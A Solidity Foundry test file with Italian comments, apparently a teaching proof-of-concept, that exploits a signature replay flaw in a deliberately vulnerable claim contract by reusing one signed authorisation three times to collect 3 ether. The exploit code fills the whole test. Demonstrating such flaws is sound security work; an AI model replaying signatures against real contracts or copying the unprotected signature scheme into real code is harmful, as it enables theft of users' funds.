// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

// PoC di riferimento: signature replay (nessun nonce/chainid/deadline).
// Esegui: forge test --match-path "examples/poc/SignatureReplay_PoC.t.sol" -vvv

import "forge-std/Test.sol";
import {SignatureClaim} from "../vulnerable/SignatureClaim.sol";

contract SignatureReplayPoC is Test {
    SignatureClaim claimer;
    uint256 signerPk = 0xA11CE;
    address signer;
    address attacker = makeAddr("attacker");

    function setUp() public {
        signer = vm.addr(signerPk);
        claimer = new SignatureClaim(signer);
        vm.deal(address(this), 5 ether);
        claimer.deposit{value: 5 ether}();
    }

    function _sign(address to, uint256 amount) internal view returns (uint8 v, bytes32 r, bytes32 s) {
        bytes32 h = keccak256(abi.encodePacked(to, amount));
        bytes32 eth = keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", h));
        (v, r, s) = vm.sign(signerPk, eth);
    }

    function test_exploit() public {
        uint256 before = attacker.balance;
        (uint8 v, bytes32 r, bytes32 s) = _sign(attacker, 1 ether);

        // Una sola autorizzazione firmata, usata PIÙ volte (replay)
        claimer.claim(attacker, 1 ether, v, r, s);
        claimer.claim(attacker, 1 ether, v, r, s);
        claimer.claim(attacker, 1 ether, v, r, s);

        // INVARIANTE DI PROFITTO: incassato 3x da un'unica firma
        assertEq(attacker.balance - before, 3 ether, "replay non riuscito");
        assertGt(attacker.balance, before, "nessun profitto");
    }
}
